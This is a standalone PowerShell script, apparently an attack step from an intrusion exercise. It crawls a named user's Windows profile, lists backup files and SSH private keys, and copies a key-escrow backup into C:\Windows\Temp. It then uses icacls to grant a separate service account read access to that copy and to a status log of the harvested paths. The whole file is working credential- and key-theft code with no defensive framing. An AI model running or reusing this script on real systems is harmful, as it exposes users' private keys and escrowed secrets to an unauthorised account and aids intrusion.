$ErrorActionPreference = 'Stop'
$profileRoot = 'C:\Users\blizzard.bear'
$statusPath = 'C:\Windows\Temp\sq10_escrow_status.txt'
$copyPath = 'C:\Windows\Temp\sq10_keyescrow_copy.bak'
$lines = New-Object System.Collections.Generic.List[string]
$lines.Add('IDENTITY=' + [Security.Principal.WindowsIdentity]::GetCurrent().Name)

try {
  $files = @(Get-ChildItem -LiteralPath $profileRoot -File -Force -Recurse -ErrorAction SilentlyContinue)
  $backups = @($files | Where-Object { $_.Extension -ieq '.bak' })
  $sshKeys = @($files | Where-Object { $_.Name -like 'id_*' -and $_.DirectoryName -match '\\[.]ssh($|\\)' })
  $lines.Add('BAK_COUNT=' + $backups.Count)
  foreach ($f in $backups) { $lines.Add('BAK=' + $f.FullName + '|BYTES=' + $f.Length) }
  $lines.Add('SSH_KEY_COUNT=' + $sshKeys.Count)
  foreach ($f in $sshKeys) { $lines.Add('SSH_KEY=' + $f.FullName) }

  $escrow = @($backups | Where-Object { $_.Name -match 'escrow' })
  if ($escrow.Count -eq 1) { $selected = $escrow[0] }
  elseif ($backups.Count -eq 1) { $selected = $backups[0] }
  else { $selected = $null }

  if ($null -ne $selected) {
    Copy-Item -LiteralPath $selected.FullName -Destination $copyPath -Force
    & icacls.exe $copyPath /grant 'RANSOMMIT\svc_sqlsummit:(R)' | Out-Null
    if ($LASTEXITCODE -ne 0) { throw ('icacls failed: ' + $LASTEXITCODE) }
    $lines.Add('COPIED=' + $selected.FullName)
    $lines.Add('COPY_PATH=' + $copyPath)
    $lines.Add('COPY_BYTES=' + (Get-Item -LiteralPath $copyPath).Length)
  }
  else { $lines.Add('COPY_SKIPPED=ambiguous_or_no_bak') }
}
catch {
  $lines.Add('ERROR=' + $_.Exception.Message)
}
finally {
  [IO.File]::WriteAllLines($statusPath, [string[]]$lines)
  & icacls.exe $statusPath /grant 'RANSOMMIT\svc_sqlsummit:(R)' | Out-Null
}
